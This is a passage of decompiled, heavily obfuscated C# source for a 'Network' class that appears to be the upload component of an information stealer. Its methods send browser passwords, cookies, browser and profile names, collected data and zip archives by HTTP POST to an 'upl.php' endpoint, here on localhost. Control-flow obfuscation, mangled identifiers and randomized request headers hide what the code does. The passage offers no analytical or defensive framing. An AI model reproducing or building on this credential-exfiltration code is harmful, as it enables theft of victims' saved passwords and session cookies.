																			}
																			case 1:
																				break;
																			}
																			break;
																		}
																	}
																}
																finally
																{
																	if (num4 < 0)
																	{
																		((IDisposable)enumerator/*cast due to .constrained prefix*/).Dispose();
																		int num10 = 0;
																		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_76595aacb7a74858801eb922ee96e0be == 0)
																		{
																			num10 = 0;
																		}
																		switch (num10)
																		{
																		case 0:
																			break;
																		}
																	}
																}
																awaiter = _003Cclient_003E5__2.SendAsync(_003Crequest_003E5__3).GetAwaiter();
																num8 = 1;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_7eea5fea1c65484982e26d7f6a0ceb69 != 0)
																{
																	num8 = 2;
																}
																break;
															}
															IL_036b:
															result = awaiter.GetResult().IsSuccessStatusCode;
															goto end_IL_02b7;
														}
														continue;
														end_IL_02b7:
														break;
													}
												}
												finally
												{
													if (num4 < 0 && _003Crequest_003E5__3 != null)
													{
														int num11 = 0;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6b3ba37cba8045438cc96cce21fb6d4b == 0)
														{
															num11 = 0;
														}
														switch (num11)
														{
														default:
															((IDisposable)_003Crequest_003E5__3).Dispose();
															break;
														}
													}
												}
												goto end_IL_0136;
											}
											IL_0285:
											list = (List<(string, string)>)obj;
											_003Crequest_003E5__3 = new HttpRequestMessage(HttpMethod.Post, "http://localhost:8081/upl.php")
											{
												Content = (HttpContent)(object)val
											};
											break;
										}
										goto IL_01c2;
										continue;
										end_IL_0136:
										break;
									}
								}
								finally
								{
									if (num4 < 0 && _003Cclient_003E5__2 != null)
									{
										int num12 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_097f6095eb29451384d9f57394f0cbbe != 0)
										{
											num12 = 0;
										}
										switch (num12)
										{
										default:
											lBTtFR3HR1LtnLT0Wj0(_003Cclient_003E5__2);
											break;
										}
									}
								}
							}
							catch
							{
								int num13 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0ecd11186c6a42fcaf4127e3397d2103 != 0)
								{
									num13 = 0;
								}
								result = num13 switch
								{
									_ => false, 
								};
							}
							break;
						}
					}
					catch (Exception exception)
					{
						int num14 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8a169cd933d7455b80de4a451953602a == 0)
						{
							num14 = 0;
						}
						switch (num14)
						{
						}
						_003C_003E1__state = -2;
						_003C_003Et__builder.SetException(exception);
						return;
					}
					_003C_003E1__state = -2;
					_003C_003Et__builder.SetResult(result);
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_537680a33edd4eddab2943a270917f4c == 0)
					{
						num2 = 0;
					}
					break;
				}
				case 0:
					return;
				}
			}
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine stateMachine)
		{
			_003C_003Et__builder.SetStateMachine(stateMachine);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine stateMachine)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(stateMachine);
		}

		internal static object BLpA323aBP9h9lTeUI4(int P_0)
		{
			return uVg4QGFFC(P_0);
		}

		internal static object CaU4CG3lRcJbFbXjVWT(object P_0)
		{
			return ((HttpClient)P_0).DefaultRequestHeaders;
		}

		internal static void lBTtFR3HR1LtnLT0Wj0(object P_0)
		{
			((IDisposable)P_0).Dispose();
		}

		internal static bool pKJtoZ39RpunCTdZfDU()
		{
			return OXTovM3vUNPhFOXMKVg == null;
		}

		internal static object KrFDG53s7ThmW6u1WWY()
		{
			return OXTovM3vUNPhFOXMKVg;
		}
	}

	private static readonly HttpClient jdWRnuMG0;

	private static readonly Random Q7OXXaiFF;

	internal static Network bRqCTBGK3WWmjo7jdQe;

	static Network()
	{
		//IL_008e: Unknown result type (might be due to invalid IL or missing references)
		//IL_0093: Unknown result type (might be due to invalid IL or missing references)
		//IL_00a7: Expected O, but got Unknown
		//IL_00ac: Expected O, but got Unknown
		mEUS4FGGOKYxpAsWk9Q();
		KkHSaDGpdLG7eYJo4de();
		int num = 1;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bd018eb9e3324d478731c8ed1ddea6ff != 0)
		{
			num = 0;
		}
		while (true)
		{
			switch (num)
			{
			default:
				return;
			case 0:
				return;
			case 1:
			{
				HttpClient val = new HttpClient();
				MiZk3PGUkw3XTt2kKk0((object)val, TimeSpan.FromMinutes(5.0));
				jdWRnuMG0 = val;
				Q7OXXaiFF = new Random();
				((HttpHeaders)uXI7a8GBur9c3J6u8as(jdWRnuMG0)).Clear();
				num = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1993f40a493941008e506d6c636c328a != 0)
				{
					num = 0;
				}
				break;
			}
			}
		}
	}

	[AsyncStateMachine(typeof(_003CCheckServer_003Ed__7))]
	public static Task<bool> CheckServer()
	{
		_003CCheckServer_003Ed__7 stateMachine = default(_003CCheckServer_003Ed__7);
		stateMachine._003C_003Et__builder = AsyncTaskMethodBuilder<bool>.Create();
		stateMachine._003C_003E1__state = -1;
		stateMachine._003C_003Et__builder.Start(ref stateMachine);
		return stateMachine._003C_003Et__builder.Task;
	}

	[AsyncStateMachine(typeof(_003CUploadData_003Ed__8))]
	public static Task<bool> UploadData(Dictionary<string, object> data, int partNumber)
	{
		_003CUploadData_003Ed__8 stateMachine = default(_003CUploadData_003Ed__8);
		stateMachine._003C_003Et__builder = AsyncTaskMethodBuilder<bool>.Create();
		stateMachine.data = data;
		stateMachine.partNumber = partNumber;
		stateMachine._003C_003E1__state = -1;
		stateMachine._003C_003Et__builder.Start(ref stateMachine);
		return stateMachine._003C_003Et__builder.Task;
	}

	[AsyncStateMachine(typeof(_003CUploadPasswords_003Ed__9))]
	[Obsolete("Use UploadData with combined Info and Passwords instead.")]
	public static Task<bool> UploadPasswords(List<Dictionary<string, string>> passwordEntries, string browserName, string profile, int partNumber)
	{
		_003CUploadPasswords_003Ed__9 stateMachine = default(_003CUploadPasswords_003Ed__9);
		stateMachine._003C_003Et__builder = AsyncTaskMethodBuilder<bool>.Create();
		stateMachine.passwordEntries = passwordEntries;
		stateMachine.browserName = browserName;
		stateMachine.profile = profile;
		stateMachine.partNumber = partNumber;
		stateMachine._003C_003E1__state = -1;
		stateMachine._003C_003Et__builder.Start(ref stateMachine);
		return stateMachine._003C_003Et__builder.Task;
	}

	[AsyncStateMachine(typeof(_003CUploadCookie_003Ed__10))]
	public static Task<bool> UploadCookie(string cookieData, string browserName, string profile, int partNumber)
	{
		_003CUploadCookie_003Ed__10 stateMachine = default(_003CUploadCookie_003Ed__10);
		stateMachine._003C_003Et__builder = AsyncTaskMethodBuilder<bool>.Create();
		stateMachine.cookieData = cookieData;
		stateMachine.browserName = browserName;
		stateMachine.profile = profile;
		stateMachine.partNumber = partNumber;
		stateMachine._003C_003E1__state = -1;
		stateMachine._003C_003Et__builder.Start(ref stateMachine);
		return stateMachine._003C_003Et__builder.Task;
	}

	[AsyncStateMachine(typeof(_003CUploadCookies_003Ed__11))]
	public static Task<bool> UploadCookies(List<Dictionary<string, object>> cookieDataList)
	{
		_003CUploadCookies_003Ed__11 stateMachine = default(_003CUploadCookies_003Ed__11);
		stateMachine._003C_003Et__builder = AsyncTaskMethodBuilder<bool>.Create();
		stateMachine.cookieDataList = cookieDataList;
		stateMachine._003C_003E1__state = -1;
		stateMachine._003C_003Et__builder.Start(ref stateMachine);
		return stateMachine._003C_003Et__builder.Task;
	}

	[AsyncStateMachine(typeof(_003CUploadZip_003Ed__12))]
	public static Task<bool> UploadZip(byte[] zipData, int partNumber)
	{
		_003CUploadZip_003Ed__12 stateMachine = default(_003CUploadZip_003Ed__12);
		stateMachine._003C_003Et__builder = AsyncTaskMethodBuilder<bool>.Create();
		stateMachine.zipData = zipData;
		stateMachine.partNumber = partNumber;
		stateMachine._003C_003E1__state = -1;
		stateMachine._003C_003Et__builder.Start(ref stateMachine);
		return stateMachine._003C_003Et__builder.Task;
	}

	private static string Mdl1g9beJ(string P_0)
	{
		string text = P_0.ToLower();
		int num2;
		string[] array = default(string[]);
		if (!(text == "ai"))
		{
			if (!yeqPIHGjIe83wd9N0uK(text, "bl"))
			{
				int num = 22;
				num2 = num;
				goto IL_0010;
			}
			array = new string[2] { "ai", "fm" };
			goto IL_00a6;
		}
		goto IL_0457;
		IL_0010:
		int num4 = default(int);
		int num3 = default(int);
		char[] array2 = default(char[]);
		string[] array3 = default(string[]);
		int num5 = default(int);
		string text2 = default(string);
		bool flag = default(bool);
		while (true)
		{
			switch (num2)
			{
			case 13:
			case 26:
				throw new ArgumentException("Unsupported pattern: " + P_0);
			case 10:
				break;
			case 11:
				num4 = 0;
				goto IL_0339;
			case 2:
				if (num3 < 6)
				{
					goto case 3;
				}
				goto case 16;
			case 3:
			case 5:
			case 7:
			case 24:
				return "X-" + new string(array2);
			case 12:
			{
				string value = array3[num5];
				if (text2.ToLower().Contains(value))
				{
					flag = true;
					num2 = 4;
					continue;
				}
				goto case 21;
			}
			case 9:
				array = new string[2] { "ai", "bl" };
				break;
			case 6:
				num5 = 0;
				num2 = 23;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_99ce07bc493449f0b310f60ae7f79e04 == 0)
				{
					num2 = 6;
				}
				continue;
			case 4:
				if (flag)
				{
					break;
				}
				if (yeqPIHGjIe83wd9N0uK(P_0, "ai"))
				{
					num2 = 25;
					continue;
				}
				goto case 19;
			case 8:
				flag = false;
				array3 = array;
				num2 = 6;
				continue;
			case 15:
				array2[3] = 'a';
				num2 = 8;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d817f9350c03405487282710a4f1954c == 0)
				{
					num2 = 18;
				}
				continue;
			case 20:
				num4++;
				goto IL_0339;
			case 16:
				array2[4] = 'F';
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_30f578e94a0f44679ce3bd7f605d71aa == 0)
				{
					num2 = 0;
				}
				continue;
			case 22:
				if (!(text == "fm"))
				{
					num2 = 26;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8c04cc63d6fa45c09808165618d470e4 == 0)
					{
						num2 = 7;
					}
					continue;
				}
				goto case 9;
			default:
				array2[5] = 'M';
				num2 = 5;
				continue;
			case 19:
				if (yeqPIHGjIe83wd9N0uK(P_0, "bl"))
				{
					num2 = 14;
					continue;
				}
				goto IL_03d1;
			case 17:
			case 23:
				if (num5 < array3.Length)
				{
					goto case 12;
				}
				goto case 4;
			case 14:
				if (num3 < 6)
				{
					goto IL_03d1;
				}
				array2[4] = 'b';
				array2[5] = 'l';
				num2 = 3;
				continue;
			case 21:
				num5++;
				num2 = 17;
				continue;
			case 18:
				array2[4] = 'i';
				num2 = 7;
				continue;
			case 1:
				goto IL_0457;
			case 25:
				{
					if (num3 >= 5)
					{
						num2 = 15;
						continue;
					}
					goto case 19;
				}
				IL_0339:
				if (num4 < num3)
				{
					array2[num4] = vse2EVGfXJbCuUbQnvI("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz", HlQlJoGYptRSx0qOfkU(Q7OXXaiFF, "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz".Length));
					num2 = 11;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_81c45de01cdf4248b3316a1b18e0a4cd == 0)
					{
						num2 = 20;
					}
				}
				else
				{
					text2 = new string(array2);
					num2 = 8;
				}
				continue;
				IL_03d1:
				if (!yeqPIHGjIe83wd9N0uK(P_0, "FM"))
				{
					num2 = 24;
					continue;
				}
				goto case 2;
			}
			break;
		}
		goto IL_00a6;
		IL_00a6:
		num3 = Q7OXXaiFF.Next(8, 15);
		array2 = new char[num3];
		num2 = 11;
		goto IL_0010;
		IL_0457:
		array = new string[2] { "bl", "fm" };
		num2 = 7;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8a169cd933d7455b80de4a451953602a != 0)
		{
			num2 = 10;
		}
		goto IL_0010;
	}

	private static string uVg4QGFFC(int P_0)
	{
		int num = 5;
		int num2 = num;
		int num3 = default(int);
		char[] array = default(char[]);
		while (true)
		{
			switch (num2)
			{
			case 5:
				num3 = NrwwoQG3vSph1iAe4Ih(Q7OXXaiFF, 5, 10);
				num2 = 4;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bed5d4f0a03148a6a1267041c003d632 == 0)
				{
					num2 = 0;
				}
				continue;
			default:
				if (num3 > 3)
				{
					num2 = 6;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_34d354a804a24a42981c3147e005d506 != 0)
					{
						num2 = 1;
					}
					continue;
				}
				goto case 1;
			case 6:
				array[3] = P_0.ToString()[0];
				break;
			case 1:
				Array.Resize(ref array, 4);
				num2 = 2;
				continue;
			case 2:
				array[3] = o6WNQfG01Y5HbgWmJ3K(P_0.ToString(), 0);
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_535a40a082c54b57bf9d2884a82ecb7a == 0)
				{
					num2 = 3;
				}
				continue;
			case 4:
			{
				array = new char[num3];
				for (int i = 0; i < num3; i++)
				{
					array[i] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"[Q7OXXaiFF.Next(g8eA34GrR0RZ8cFckFu("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"))];
				}
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_89c7070af56a4aa08a61eabe6a1d6035 != 0)
				{
					num2 = 0;
				}
				continue;
			}
			case 3:
				break;
			}
			break;
		}
		return new string(array);
	}

	internal static void mEUS4FGGOKYxpAsWk9Q()
	{
		jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
	}

	internal static void KkHSaDGpdLG7eYJo4de()
	{
		XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
	}

	internal static void MiZk3PGUkw3XTt2kKk0(object P_0, TimeSpan P_1)
	{
		((HttpClient)P_0).Timeout = P_1;
	}

	internal static object uXI7a8GBur9c3J6u8as(object P_0)
	{
		return ((HttpClient)P_0).DefaultRequestHeaders;
	}

	internal static bool W4k4uNGS2Baj1WJ9xAg()
	{
		return bRqCTBGK3WWmjo7jdQe == null;
	}

	internal static Network QTWhoJGL7X8bmUNmxlY()
	{
		return bRqCTBGK3WWmjo7jdQe;
	}

	internal static bool yeqPIHGjIe83wd9N0uK(object P_0, object P_1)
	{
		return (string?)P_0 == (string?)P_1;
	}

	internal static int HlQlJoGYptRSx0qOfkU(object P_0, int P_1)
	{
		return ((Random)P_0).Next(P_1);
	}

	internal static char vse2EVGfXJbCuUbQnvI(object P_0, int P_1)
	{
		return ((string)P_0)[P_1];
	}

	internal static int NrwwoQG3vSph1iAe4Ih(object P_0, int P_1, int P_2)
	{
		return ((Random)P_0).Next(P_1, P_2);
	}

	internal static int g8eA34GrR0RZ8cFckFu(object P_0)
	{
		return ((string)P_0).Length;
	}

	internal static char o6WNQfG01Y5HbgWmJ3K(object P_0, int P_1)
	{
		return ((string)P_0)[P_1];
	}
}
